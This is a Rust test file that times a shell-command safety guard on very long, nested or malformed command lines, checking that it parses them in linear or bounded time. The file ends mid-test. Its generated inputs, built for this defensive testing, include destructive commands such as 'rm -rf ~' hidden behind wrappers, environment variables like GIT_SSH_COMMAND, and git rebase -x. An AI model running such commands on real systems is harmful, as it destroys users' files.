//! The time the shell guard takes over the worst lines it is given: every
//! test of the guard that reads the clock is here, and no other test file
//! reads it. These are timed, so they run one at a time (`SERIAL`), and in a
//! binary of their own, which `just timing` runs alone in an optimized build:
//! a clock read while other tests hammer the cores measures the machine, not
//! the guard. What the guard answers for each of these lines is checked
//! beside the rules, in every build; here only the time is.

mod common;
mod noise;

use std::fmt::Write as _;
use std::sync::{Mutex, MutexGuard, PoisonError};
use std::time::{Duration, Instant};

use common::lines::{
    after, clients_after_a_big_group, cmd_commands_read_again, cmd_nested_before_two_ways,
    dash_c_chain, deep_traps, distinct_folders, dotglob_loops, doubled_names,
    exec_options_then_redirects, finds_in_finds_of_heavy_arguments, homes_from_the_working_folder,
    input_redirects_over_many_units, latex_rows, listing_chain, long_alias, long_code,
    long_hidden_listings, long_item_cmdlet_lines, long_program_calls, long_ruby_code, many_chdirs,
    many_definitions_that_may_not_run, many_functions_that_move_the_line, names,
    names_set_many_times, nested_do_strings, nested_outputs, numbered,
    one_function_defined_and_called_many_times, open_bracket_shapes, open_brackets, operator_run,
    operator_run_is_code, redirects_and_substitutions, too_much_said, two_way_calls_then,
    variable_chain, wide_traps, wrapper_shapes, Shape, CHDIR_SHAPES, CMD_CHAINS, CMD_JOINED_LINES,
    EXTENDED_GLOB, FIND_EXPRESSIONS, HOME_FROM_PWD, LATEX_ROWS, OPERATOR_HOLDERS, OPERATOR_RUNS,
    OUTPUT_SHAPES, PACKAGE_RUNNERS, VARIABLE_COPIES, VBS_MARKERS,
};
use common::{
    assert_linear_by, assert_within, at, filled, head, linear_by, posix, report, steady_by, under,
    windows, Maker, STAGE_SIZES, STEADY_SIZES,
};
use milo_guards_shell::{classify, effect, explain, Paths, Protected, Secret, Shell};
use noise::{paths_for, wide_lines, SHELLS};

/// Held for the whole of a timed test, so no two are timed at once.
static SERIAL: Mutex<()> = Mutex::new(());

fn serial() -> MutexGuard<'static, ()> {
    SERIAL.lock().unwrap_or_else(PoisonError::into_inner)
}

/// How long `classify` takes to judge `line`: the best of three runs, so a
/// busy machine slows it less.
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only a test times it, to catch a quadratic read"
)]
fn took(line: &str, shell: Shell, paths: &Paths) -> Duration {
    (0..3)
        .map(|_| {
            let started = Instant::now();
            let _ = classify(line, shell, paths);
            started.elapsed()
        })
        .min()
        .unwrap_or_default()
}

/// A line of a quarter of the size takes about a quarter of the time of
/// `classify`; one that is read in quadratic time takes sixteen times as
/// long (`assert_linear_by`, with the time of [`took`]).
fn assert_linear(what: &str, shell: Shell, paths: &Paths, line: impl Fn(usize) -> String) {
    assert_linear_by(what, |line| took(line, shell, paths), line);
}

/// How the time of a row of a timed table grows with its length.
#[derive(Clone, Copy)]
enum Time {
    /// With the length: the row at the length limit takes about four times
    /// as long as the row a quarter as long, not sixteen (`assert_linear`).
    Grows,
    /// Up to a count or a budget the guard reads to, and no further: past
    /// it a longer line is no slower, so two lengths do not show how the
    /// time grows below it. At each of [`STEADY_SIZES`], below and past the
    /// count, the row four times as long takes at most ten times as long
    /// (`steady_by`). They were held to a fixed 250 ms, which measured the
    /// machine: one went past it on GitHub's runner (`${` nested in
    /// PowerShell, 263 ms at 2 KB), and the slowest took 30 to 60 ms here,
    /// within half of it on a runner two to four times slower.
    Stops,
}

use Time::{Grows, Stops};

/// What makes a row of a timed table of the size it is given, boxed, so
/// that a table holds rows that keep what they build from.
type Grown = Box<dyn Fn(usize) -> String>;

impl Time {
    /// Holds the row `line` makes, of the size it is given, to how its time
    /// grows, with the time of a line taken by `took`, and says what is
    /// wrong if it does not, so a table names every row that is.
    fn holds(
        self,
        what: &str,
        took: impl Fn(&str) -> Duration,
        line: impl Fn(usize) -> String,
    ) -> Result<(), String> {
        match self {
            Grows => linear_by(what, took, line),
            Stops => steady_by(what, &STEADY_SIZES, took, line),
        }
    }
}

#[test]
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch a stall"
)]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn wide_random_lines_stay_quick() {
    let _serial = serial();
    // The time a turn can wait for one line, with room for a machine several
    // times slower and busy: lines this short take microseconds.
    const WORST: Duration = Duration::from_millis(500);
    let mut worst = (Duration::ZERO, String::new());
    for line in wide_lines() {
        for shell in SHELLS {
            let paths = paths_for(shell);
            let started = Instant::now();
            let _ = classify(&line, shell, &paths);
            let took = started.elapsed();
            if took > worst.0 {
                worst = (took, line.clone());
            }
        }
    }
    assert!(
        under("the slowest wide random line", worst.0, WORST),
        "{:?} for {:?}",
        worst.0,
        worst.1
    );
}

#[test]
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch an explosion"
)]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn finds_in_finds_are_read_in_time_whatever_their_arguments_weigh() {
    let _serial = serial();
    // The lines of `finds_in_finds_of_heavy_arguments`: an optimized build
    // reads each in tens of milliseconds; the bound leaves room for a
    // machine several times slower and busy.
    const LIMIT: Duration = Duration::from_secs(2);
    for (what, line) in &finds_in_finds_of_heavy_arguments() {
        let started = Instant::now();
        let _ = classify(line, Shell::Posix, &posix());
        let took = started.elapsed();
        assert!(under(what, took, LIMIT), "{what}: {took:?}");
    }
}

/// How long `classify` and `effect` take on `line` together, the quickest of
/// three runs.
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch a stall"
)]
fn took_with_effect(line: &str, shell: Shell, paths: &Paths) -> Duration {
    (0..3)
        .map(|_| {
            let started = Instant::now();
            let _ = classify(line, shell, paths);
            let _ = effect(line, shell, paths);
            started.elapsed()
        })
        .min()
        .unwrap_or_default()
}

/// `unit` repeated between `head` and `tail` to fill `size` bytes, or no
/// `unit` when they fill it already.
fn fit(unit: &str, head: &str, tail: &str, size: usize) -> String {
    let count = size.saturating_sub(head.len() + tail.len()) / unit.len();
    format!("{head}{}{tail}", unit.repeat(count))
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn lines_up_to_the_length_limit_are_read_in_linear_time() {
    let _serial = serial();
    // The longest line there is, in the shapes a real or a broken line takes,
    // and each a quarter as long: the one takes about four times as long as
    // the other, `classify` and `effect` together. A POSIX line that turns
    // zsh's `extendedglob` on costs up to about twice as much: a word or
    // redirect the option reads another way is judged both ways, and a line
    // with a loop or a function body is read a second time; that doubles
    // both lengths alike.
    let nested = |open: &str, size: usize| {
        let count = (size - 4) / (open.len() + 1);
        format!("{}echo{}", open.repeat(count), ")".repeat(count))
    };
    // The separator that ends a command in `shell`: `;` is one in POSIX shell
    // and PowerShell, and a space in cmd, where `&` is.
    let chain = |shell: Shell| match shell {
        Shell::Cmd => "echo x & ",
        _ => "echo x; ",
    };
    let shapes = |shell: Shell| -> [(&str, Grown); 21] {
        let chain = chain(shell);
        [
            ("a chain", Box::new(move |size| fit(chain, "", "", size))),
            (
                "a pipeline",
                Box::new(|size| fit("echo x | ", "", "cat", size)),
            ),
            (
                "a conjunction",
                Box::new(|size| fit("echo x && ", "", "echo", size)),
            ),
            ("one word", Box::new(|size| fit("a", "echo ", "", size))),
            (
                "a quote left open",
                Box::new(|size| fit("a", "echo '", "", size)),
            ),
            ("a string", Box::new(|size| fit("a", "echo \"", "\"", size))),
            ("redirects", Box::new(|size| fit("echo >a; ", "", "", size))),
            // Each redirect of a command is read once, whatever the redirects
            // before it on the same command.
            (
                "redirects on one command",
                Box::new(|size| fit(" > a", "echo y", "", size)),
            ),
            ("brackets", Box::new(|size| fit("[", "echo ", "", size))),
            (
                "substitutions left open",
                Box::new(|size| fit("$(", "echo ", "", size)),
            ),
            (
                "parentheses nested",
                Box::new(move |size| nested("(", size)),
            ),
            (
                "substitutions nested",
                Box::new(move |size| nested("$(", size)),
            ),
            (
                "blocks left open",
                Box::new(|size| fit("if x; then ", "", "", size)),
            ),
            (
                "loops left open",
                Box::new(|size| fit("for i in a b; do ", "", "", size)),
            ),
            (
                "here-documents left open",
                Box::new(|size| fit("cat <<EOF; ", "", "", size)),
            ),
            // Each name a stop is given is matched against the processes the
            // system needs and the ones that protect it.
            (
                "pkill operands",
                Box::new(|size| fit(" x", "pkill", "", size)),
            ),
            (
                "pkill -f operands",
                Box::new(|size| fit(" x", "pkill -f", "", size)),
            ),
            (
                "killall operands",
                Box::new(|size| fit(" x", "killall", "", size)),
            ),
            (
                "Stop-Process names",
                Box::new(|size| fit(",x", "Stop-Process -Name x", "", size)),
            ),
            // Each splat of a table the line writes out binds its entries:
            // as many as a splat binds, and a table too big to bind.
            (
                "splats of a table",
                Box::new(|size| fit("Set-Content @p; ", &splatted(16), "", size)),
            ),
            (
                "splats of a big table",
                Box::new(|size| fit("Set-Content @p; ", &splatted(at(1500, size)), "", size)),
            ),
        ]
    };
    // PowerShell reads brackets and loops it cannot parse only to a count:
    // the openers left open, counted before it parses, and the recoveries
    // its grammar makes.
    let time = |shell: Shell, what: &str| {
        let counted = [
            "brackets",
            "substitutions left open",
            "parentheses nested",
            "substitutions nested",
            "loops left open",
        ];
        if shell == Shell::PowerShell && counted.contains(&what) {
            Stops
        } else {
            Grows
        }
    };
    let mut wrong = Vec::new();
    for shell in SHELLS {
        let paths = paths_for(shell);
        for (what, line) in shapes(shell) {
            assert!(line(64 * 1024).len() <= 64 * 1024, "{what}");
            if let Err(row) = time(shell, what).holds(
                &format!("{what} in {shell:?}"),
                |line| took_with_effect(line, shell, &paths),
                line,
            ) {
                wrong.push(row);
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

#[test]
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch an explosion"
)]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
#[expect(
    clippy::too_many_lines,
    reason = "one test over many cases, read top to bottom"
)]
fn wrappers_that_build_their_command_are_read_in_time() {
    let _serial = serial();
    // `parallel` builds a line for each job from its command and its values,
    // and `wsl`, `env -S`, `nix run`, `nix shell`, `nix-shell`, `limactl
    // shell`, `sem` and the other runners read their words as a command.
    // An optimized build reads each in a tenth of the bound or less.
    const LIMIT: Duration = Duration::from_secs(2);
    let values = |count: usize, each: usize| {
        (0..count)
            .map(|at| format!("{at:0each$}"))
            .collect::<Vec<_>>()
            .join(" ")
    };
    let rows = [
        // Every value put in at each of many replacement strings.
        format!(
            "parallel echo {} ::: {}",
            "{}".repeat(8_000),
            values(255, 120)
        ),
        format!(
            "parallel echo {} ::: {}",
            "{1}".repeat(5_000),
            values(255, 120)
        ),
        // A long command run with many values.
        format!(
            "parallel echo {} ::: {}",
            "a".repeat(60_000),
            values(255, 4)
        ),
        format!(
            "parallel -q echo {} ::: {}",
            "a b ".repeat(15_000),
            values(255, 4)
        ),
        // Replacement strings that never close.
        format!("parallel echo {} ::: a b", "{".repeat(64_000)),
        format!("parallel echo {} ::: a b", "{1".repeat(32_000)),
        // A long replacement string, looked for at each byte.
        format!(
            "parallel -I {}b echo {} ::: x y",
            "a".repeat(20_000),
            "a".repeat(40_000)
        ),
        format!("parallel -I '' echo {} ::: x y", "a".repeat(60_000)),
        // Many sources.
        format!("parallel echo{}", " ::: a".repeat(10_000)),
        format!("parallel echo{}", " :::".repeat(15_000)),
        format!("parallel echo{}", " ::: a b".repeat(7_000)),
        format!("parallel{}", " ::: a".repeat(10_000)),
        format!("parallel ::: {} ::: {}", "a".repeat(30_000), values(255, 4)),
        // Many options.
        format!("parallel{} echo ::: a", " --jo x".repeat(9_000)),
        format!("parallel{} echo ::: a", " -j 1".repeat(12_000)),
        // Nested wrappers.
        format!("{}echo ::: a b", "parallel ".repeat(6_000)),
        format!("{}rm -rf ~", "strace -f chronic ".repeat(3_000)),
        format!("wsl {}", "a b ".repeat(16_000)),
        format!("wsl -e {}", "'a b' ".repeat(10_000)),
        format!("{}rm -rf ~", "wsl ".repeat(16_000)),
        format!("{}rm -rf ~", "env -S".repeat(10_000)),
        format!("env -S'{}'", "a ".repeat(32_000)),
        format!("nix run{} nixpkgs#hello -- rm", " --arg a b".repeat(6_000)),
        format!("nix shell{} -c rm", " nixpkgs#a".repeat(6_000)),
        format!("nix develop{} -c rm", " -vvL".repeat(12_000)),
        format!("{}rm -rf ~", "nix shell x -c ".repeat(4_000)),
        format!("nix --frobnicate{} shell -c rm", " a".repeat(30_000)),
        format!("nix-shell{} ls", " --run".repeat(10_000)),
        format!("nix-shell -p{} --run ls", " a".repeat(30_000)),
        format!("limactl shell{} default rm", " --shell a".repeat(6_000)),
        format!("{}rm -rf ~", "limactl shell default ".repeat(2_500)),
        format!("{}rm -rf ~", "sem ".repeat(16_000)),
        format!("sem{} rm", " -j 1".repeat(12_000)),
        format!("launchctl submit{} -- rm -rf ~", " -l x".repeat(12_000)),
        format!("script{} /dev/null rm", " -t 1".repeat(12_000)),
        format!("script{} -c ls /dev/null", " -t 1".repeat(12_000)),
        format!("doppler run{} -- rm", " -p x".repeat(12_000)),
        format!("aws-vault exec{} prod -- rm", " -d 1h".repeat(10_000)),
        format!("ls | xargs sh -c '{}' _", "rm -rf \"$1\"; ".repeat(4_000)),
        // Archivers: every operand under every pattern of `zip -i`, the
        // commands `tar` and `zip` run, and the options `ZIPOPT` gives.
        format!(
            "zip -m x.zip{} -i{}",
            " src".repeat(8_000),
            " '*.log'".repeat(4_000)
        ),
        format!("zip -m x.zip{} -i{}", " a".repeat(250), " b".repeat(250)),
        format!("tar -xf x.tar{}", " --to-command='rm a'".repeat(3_000)),
        format!("tar -cf x.tar -C a{} src", " -I 'gzip -9'".repeat(4_000)),
        format!("zip -T{} x.zip src", " -TT 'unzip -t'".repeat(4_000)),
        format!("{}zip -r x.zip src", "ZIPOPT='-q -m' ".repeat(4_000)),
        format!("ZIPOPT='{}' zip -r x.zip src", "-q ".repeat(20_000)),
        // A value read again at each of many `zip` calls: one too long to
        // split, one as long as the guard splits, and many assignments.
        format!(
            "export ZIPOPT='{}'; {}",
            "-q ".repeat(10_000),
            "zip x; ".repeat(5_000)
        ),
        format!(
            "export ZIPOPT='{}'; {}",
            "-q ".repeat(64),
            "zip x; ".repeat(9_000)
        ),
        format!(
            "export ZIP='{}'; {}",
            "\"-q\" ".repeat(64),
            "zip x; ".repeat(9_000)
        ),
        format!("{}{}", "ZIPOPT=-q; ".repeat(4_000), "zip x; ".repeat(3_000)),
        format!(
            "{}{}",
            "ZIPOPT+=-q; ".repeat(4_000),
            "zip x; ".repeat(2_000)
        ),
        format!("rar m x.rar{}", " ~/a".repeat(15_000)),
        // Package and environment runners: words of yarn taken off, options
        // a table does not list (each may take the word after it), lines
        // run side by side, nested runners.
        format!("yarn{} rimraf ~", " workspace a".repeat(5_000)),
        format!("yarn{} exec rm", " workspaces foreach -A".repeat(2_500)),
        format!("uvx{} rimraf ~", " --a x".repeat(10_000)),
        format!("pipx run{} rimraf ~", " -q".repeat(20_000)),
        format!("concurrently {}", "'rm -rf ~' ".repeat(5_000)),
        format!("npm-run-all {}", "'a:*' ".repeat(10_000)),
        format!("{}rm -rf ~", "poetry run ".repeat(5_000)),
        format!("{}rm -rf ~", "corepack npx ".repeat(4_000)),
        format!("{}rm -rf ~", "npx cross-env A=1 ".repeat(3_000)),
        format!("mise exec{} -- rm -rf ~", " a@1".repeat(12_000)),
        // A command set once in the environment and run by each `npx`, and
        // placeholders each filled in with every word passed on.
        format!(
            "export npm_config_call='{}'; {}",
            "rm -rf ~; ".repeat(4_800),
            "npx; ".repeat(200)
        ),
        format!(
            "export npm_config_call='rm -rf ~'; {}",
            "npx; ".repeat(12_000)
        ),
        format!(
            "concurrently -P '{}' -- {}",
            "rm {@}; ".repeat(2_000),
            "a ".repeat(12_000)
        ),
        format!(
            "{}rm -rf ~",
            "micromamba --log-level info run ".repeat(1_500)
        ),
        format!("micromamba{} run rm -rf ~", " --a x".repeat(10_000)),
        // A command a variable names, set once and run by each program that
        // reads it, set again and again, or set to many values; and
        // commands options name, many times over.
        format!(
            "export GIT_SSH_COMMAND='{}'; {}",
            "rm -rf ~; ".repeat(4_800),
            "git fetch; ".repeat(200)
        ),
        format!(
            "export GIT_SSH_COMMAND='rm -rf ~'; {}",
            "git fetch; ".repeat(5_000)
        ),
        format!(
            "{}{}",
            "export PAGER=a; ".repeat(2_000),
            "git log; ".repeat(3_000)
        ),
        format!(
            "{}{}",
            (0..2_000).fold(String::new(), |line, at| line
                + "PAGER=a"
                + &at.to_string()
                + "; "),
            "git log; ".repeat(2_000)
        ),
        format!("git rebase{} HEAD~1", " -x 'rm -rf ~'".repeat(4_000)),
        format!("ssh{} host", " -o ProxyCommand=a".repeat(3_000)),
        format!("fd -x rm{}", " -rf".repeat(15_000)),
        // Launchers read a command after their options, in turn.
        format!("{}rm -rf ~", "tsp -n ".repeat(9_000)),
        format!("{}rm -rf ~", "xterm -e ".repeat(7_000)),
        format!("wt{}", " nt cmd /c rd \\;".repeat(3_500)),
        format!("psexec{} cmd", " -i".repeat(20_000)),
    ];
    for line in &rows {
        assert!(line.len() <= 64 * 1024, "{}", line.len());
        let started = Instant::now();
        let _ = classify(line, Shell::Posix, &posix());
        let took = started.elapsed();
        assert!(
            under(&head(line), took, LIMIT),
            "{took:?} for {:?}",
            &line[..40]
        );
    }
}

#[test]
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch a stall"
)]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn cmd_commands_read_again_are_read_in_time() {
    let _serial = serial();
    // Each command of `cmd_commands_read_again` is read again as a statement
    // of its own, and holds the rest of the line: repeated, the line would
    // be read once for each. An optimized build reads each in a tenth of the
    // bound or less.
    const LIMIT: Duration = Duration::from_secs(2);
    let paths = paths_for(Shell::Cmd);
    for line in &cmd_commands_read_again() {
        let started = Instant::now();
        let _ = classify(line, Shell::Cmd, &paths);
        let took = started.elapsed();
        assert!(
            under(&head(line), took, LIMIT),
            "{took:?} for {:?}",
            &line[..40]
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn cmd_lines_with_the_vbs_marker_are_read_in_linear_time() {
    let _serial = serial();
    // cmd's grammar reads such a line as one comment, and the guard reads it
    // once more with a caret before each marker, as the command cmd runs.
    // What each line gets is in `tests/cmd_comments.rs`.
    let paths = windows();
    for (what, line) in VBS_MARKERS {
        assert_linear(what, Shell::Cmd, &paths, line);
    }
}

/// Holds the time `took` of a line to at most `most` times the time `plain`
/// of the same line without what is being checked, and `extra` besides, for
/// a machine's timer: a slow or busy machine slows both alike, so its speed
/// cancels out, and a fixed bound would measure it. Says what is wrong if
/// not. It prints the share of the bound the line took (`report`).
fn no_slower_than(
    what: &str,
    took: Duration,
    plain: Duration,
    most: u32,
    extra: Duration,
) -> Result<(), String> {
    let bound = plain * most + extra;
    report(
        &format!("{took:.1?} of {bound:.1?}, {most} times {plain:.1?} and {extra:?}: {what}"),
        took.as_secs_f64() / bound.as_secs_f64(),
    );
    if took <= bound {
        Ok(())
    } else {
        Err(format!(
            "{what}: {took:?}, past {most} times the {plain:?} of the line without it, and {extra:?}"
        ))
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn cmd_texts_read_again_before_a_line_read_two_ways_are_read_in_time() {
    let _serial = serial();
    // `^%CD:~0,0%"` is read both ways, with command extensions on and off. A
    // text the guard reads again inside the line (a `call`, a `rem.` or a
    // label a caret and a line break join to the next line) was read both
    // ways again, and each such text in it again: each level doubled the
    // time, up to a budget of work it stopped at, 40 to 130 ms for lines of
    // 100 to 600 bytes, which a line without the texts takes a tenth of a
    // millisecond or less. The line is read both ways once, whole, and each
    // text inside it as the line is read, so the time grows with the depth,
    // and each line takes at most thirty times as long, and 5 ms for the
    // timer, as the line of the same length that reads each unit as a plain
    // command or line (the caret a space, `call` an `echo`): about seven times
    // at the most here, where the doubling read took over a hundred times.
    let paths = paths_for(Shell::Cmd);
    let plain = |line: &str| line.replace("^\n", " \n").replace("call ", "echo ");
    let mut wrong = Vec::new();
    for (what, line) in &cmd_nested_before_two_ways() {
        let without = plain(line);
        assert_eq!(without.len(), line.len(), "{what}");
        if let Err(row) = no_slower_than(
            &format!("{what} then the line read two ways"),
            took(line, Shell::Cmd, &paths),
            took(&without, Shell::Cmd, &paths),
            30,
            Duration::from_millis(5),
        ) {
            wrong.push(row);
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn chains_of_cmd_lines_a_caret_and_line_break_join_are_read_in_time() {
    let _serial = serial();
    // Each line of a chain of labels, comments and `rem` lines that a caret
    // and a line break join was read again with all the lines after it, up
    // to the budget of text read again: 40 ms for 2 KB, and about as much
    // for 60 KB, so the time of two lengths of it shows nothing, as it grew
    // no faster than a chain that is read once. The lines that hold only a
    // label, a comment or a `rem` are passed over, and the chain is read
    // once: it takes about four times as long for a line four times as long
    // (`assert_linear`), and at 2 KB, where the budget is the most of the
    // time, less than the chain of the same length whose lines no caret
    // joins, which is a statement for each: at most twice as long, and 0.2 ms
    // for the timer, not the ten or more times as long it took.
    let paths = paths_for(Shell::Cmd);
    let mut wrong = Vec::new();
    for (what, line) in CMD_CHAINS {
        assert_linear(what, Shell::Cmd, &paths, line);
        let joined = line(2 * 1024);
        let apart = joined.replace("^\n", " \n");
        assert_eq!(apart.len(), joined.len(), "{what}");
        if let Err(row) = no_slower_than(
            &format!("{what} of 2 KB"),
            took(&joined, Shell::Cmd, &paths),
            took(&apart, Shell::Cmd, &paths),
            2,
            Duration::from_micros(200),
        ) {
            wrong.push(row);
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    // A line joined to the one after it is read again on its own, as the
    // command it may be: the statements are many, and each costs the same.
    let (what, line) = CMD_JOINED_LINES;
    assert_linear(what, Shell::Cmd, &paths, line);
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn find_expressions_are_read_in_linear_time() {
    let _serial = serial();
    // A `find` expression is read for `.git` and its entries below each
    // folder searched: its name and path patterns are asked of every name
    // `.git` holds, and a path pattern again for each folder.
    let paths = posix();
    for (what, line) in FIND_EXPRESSIONS {
        assert_linear(what, Shell::Posix, &paths, line);
    }
}

/// A line of `unit` repeated to at most `size` bytes between `head` and
/// `tail`, which hold the characters past ASCII `here` writes.
fn repeated(head: &str, unit: &str, tail: &str, size: usize) -> String {
    let count = size.saturating_sub(head.len() + tail.len()) / unit.len();
    format!("{head}{}{tail}", unit.repeat(count))
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn characters_a_library_may_class_are_read_in_linear_time() {
    let _serial = serial();
    // The grammar is handed none of them, and the text is read once for the
    // places a scanner asks about, however its quotes, substitutions and
    // here-documents nest.
    let paths = posix();
    // Each row: a head, the unit repeated and a tail.
    let rows = [
        ("words past ASCII", "ls ", "caf\u{e9} ", ""),
        ("letters past ASCII", "ls ", "a\u{3b1}\u{65e5} ", ""),
        (
            "quoted text past ASCII",
            "echo \"",
            "caf\u{e9} \u{3000}",
            "\"",
        ),
        (
            "a here-document of lines that start with one",
            "cat <<EOF\n",
            "\u{e9}x\n",
            "EOF",
        ),
        (
            "a quoted here-document of such lines",
            "cat <<'EOF'\n",
            "\u{3000}x\n",
            "EOF",
        ),
        (
            "a here-document of substitutions",
            "cat <<EOF\n",
            "$(ls \u{e9})\n",
            "EOF",
        ),
    ];
    for (what, head, unit, tail) in rows {
        assert_linear(what, Shell::Posix, &paths, |size| {
            repeated(head, unit, tail, size)
        });
    }
    // Quotes and substitutions nested, one character at each level, cost no
    // more than the same line in ASCII.
    for depth in [4, 8, 40] {
        let nested = |character: &str| {
            let mut line = String::new();
            for _ in 0..depth {
                let _ = write!(line, "echo \"{character}$(");
            }
            let _ = write!(line, "ls {character}");
            line.push_str(&")\"".repeat(depth));
            line
        };
        let (ascii, wide) = (
            took(&nested("a"), Shell::Posix, &paths),
            took(&nested("\u{e9}"), Shell::Posix, &paths),
        );
        assert!(
            no_slower_than(
                &format!("{depth} levels of quotes and substitutions"),
                wide,
                ascii,
                3,
                Duration::from_millis(5)
            )
            .is_ok(),
            "{depth} levels: {wide:?}, in ASCII {ascii:?}"
        );
    }
}

/// Distinct words, each `/a` and a number, of at most `size` bytes in all.
fn distinct_words(size: usize) -> String {
    let mut words = String::new();
    let mut at = 0;
    loop {
        let word = format!(" /a{at}");
        if words.len() + word.len() > size {
            return words;
        }
        words.push_str(&word);
        at += 1;
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_shell_given_many_flags_and_words_is_read_in_linear_time() {
    let _serial = serial();
    // A cluster of letters, known or not, a run of options and many distinct
    // words after them: each is read once, whatever the shell's table says.
    let paths = posix();
    let shapes: [(&str, Grown); 9] = [
        (
            "sh -c -EEE… x",
            Box::new(|size| format!("sh -c -{} x", "E".repeat(size.saturating_sub(9)))),
        ),
        (
            "sh -c -ZZZ… x",
            Box::new(|size| format!("sh -c -{} x", "Z".repeat(size.saturating_sub(9)))),
        ),
        (
            "sh -c -E /a0 /a1 …",
            Box::new(|size| format!("sh -c -E{}", distinct_words(size.saturating_sub(8)))),
        ),
        (
            "sh -c -Z /a0 /a1 …",
            Box::new(|size| format!("sh -c -Z{}", distinct_words(size.saturating_sub(8)))),
        ),
        (
            "sh -c -E -E -E … x",
            Box::new(|size| format!("sh -c {}x", "-E ".repeat(size.saturating_sub(8) / 3))),
        ),
        (
            "fish -c a -c a … x",
            Box::new(|size| format!("fish {}x", "-c a ".repeat(size.saturating_sub(7) / 5))),
        ),
        (
            "fish -C a -C a … x",
            Box::new(|size| format!("fish {}x", "-C a ".repeat(size.saturating_sub(7) / 5))),
        ),
        (
            "tcsh -c a -c a … x",
            Box::new(|size| format!("tcsh {}x", "-c a ".repeat(size.saturating_sub(7) / 5))),
        ),
        (
            "bash -rcfile a -rcfile a … x",
            Box::new(|size| format!("bash {}x", "-rcfile a ".repeat(size.saturating_sub(7) / 10))),
        ),
    ];
    for (what, line) in &shapes {
        assert_linear(what, Shell::Posix, &paths, line);
    }
}

/// `word` in double quotes, so that a shell given it reads it back.
fn double_quoted(word: &str) -> String {
    let mut quoted = String::from("\"");
    for c in word.chars() {
        if matches!(c, '\\' | '"' | '$' | '`') {
            quoted.push('\\');
        }
        quoted.push(c);
    }
    quoted.push('"');
    quoted
}

/// `program` given `fan` codes (`-c`), each a `program` given `fan` codes,
/// to `depth` levels, in the quotes of each level.
fn nested_codes(program: &str, fan: usize, depth: usize) -> String {
    let mut code = "true".to_string();
    for _ in 0..depth {
        let mut line = program.to_string();
        for _ in 0..fan {
            line.push_str(" -c ");
            line.push_str(&double_quoted(&code));
        }
        code = line;
    }
    code
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn codes_of_a_shell_nested_in_codes_cost_no_more_than_tcsh_reads() {
    let _serial = serial();
    // tcsh reads each code once; fish reads them as one script and each on
    // its own besides, which nested costs twice as much at each level, so a
    // line that gives fish more than 16 commands in all, nested ones too, is
    // not read (`MAX_FISH_CODES`). A 46 KB line of three levels of fourteen
    // took five times as long as tcsh's, and four levels of six, seven.
    let paths = posix();
    for (fan, depth) in [(14, 3), (6, 4), (2, 3), (4, 2)] {
        let (fish, tcsh) = (
            nested_codes("fish", fan, depth),
            nested_codes("tcsh", fan, depth),
        );
        assert!(fish.len() <= 64 * 1024, "{fan} codes, {depth} levels");
        let (fish, tcsh) = (
            took(&fish, Shell::Posix, &paths),
            took(&tcsh, Shell::Posix, &paths),
        );
        assert!(
            fish <= tcsh * 2 + Duration::from_millis(5),
            "{fan} codes in {depth} levels: fish {fish:?}, tcsh {tcsh:?}"
        );
    }
    // One `-C` code that fills the line is read once, as a `-c` one is: it
    // was read three times, joined, alone and as a command the line names.
    let big = format!("'echo {}'", "a; ".repeat(60_000 / 3));
    let (init, command) = (
        took(&format!("fish -C {big}"), Shell::Posix, &paths),
        took(&format!("fish -c {big}"), Shell::Posix, &paths),
    );
    assert!(
        init <= command * 3 / 2 + Duration::from_millis(5),
        "fish -C {init:?}, fish -c {command:?}"
    );
    // At the cap: sixteen codes that fill the line are read once alone and
    // once joined, two readings of the line, and one more is not read.
    let code = |size: usize| format!("echo {}", "a; ".repeat(size / 3));
    for (codes, most) in [(16, 3), (17, 1)] {
        let line = |program: &str| {
            let mut line = program.to_string();
            for _ in 0..codes {
                let _ = write!(line, " -c '{}'", code(3_700));
            }
            line
        };
        let (fish, tcsh) = (line("fish"), line("tcsh"));
        assert!(fish.len() <= 64 * 1024, "{codes} codes");
        let (fish, tcsh) = (
            took(&fish, Shell::Posix, &paths),
            took(&tcsh, Shell::Posix, &paths),
        );
        assert!(
            fish <= tcsh * most + Duration::from_millis(5),
            "{codes} codes: fish {fish:?}, tcsh {tcsh:?}"
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn lines_over_named_secrets_are_read_in_linear_time() {
    let _serial = serial();
    // With a secret named in the workspace no plain name there is skipped
    // unread: each is looked up among the named paths, and each pattern
    // matched against them, from the line's folder and from one a `cd` the
    // guard cannot follow moved to.
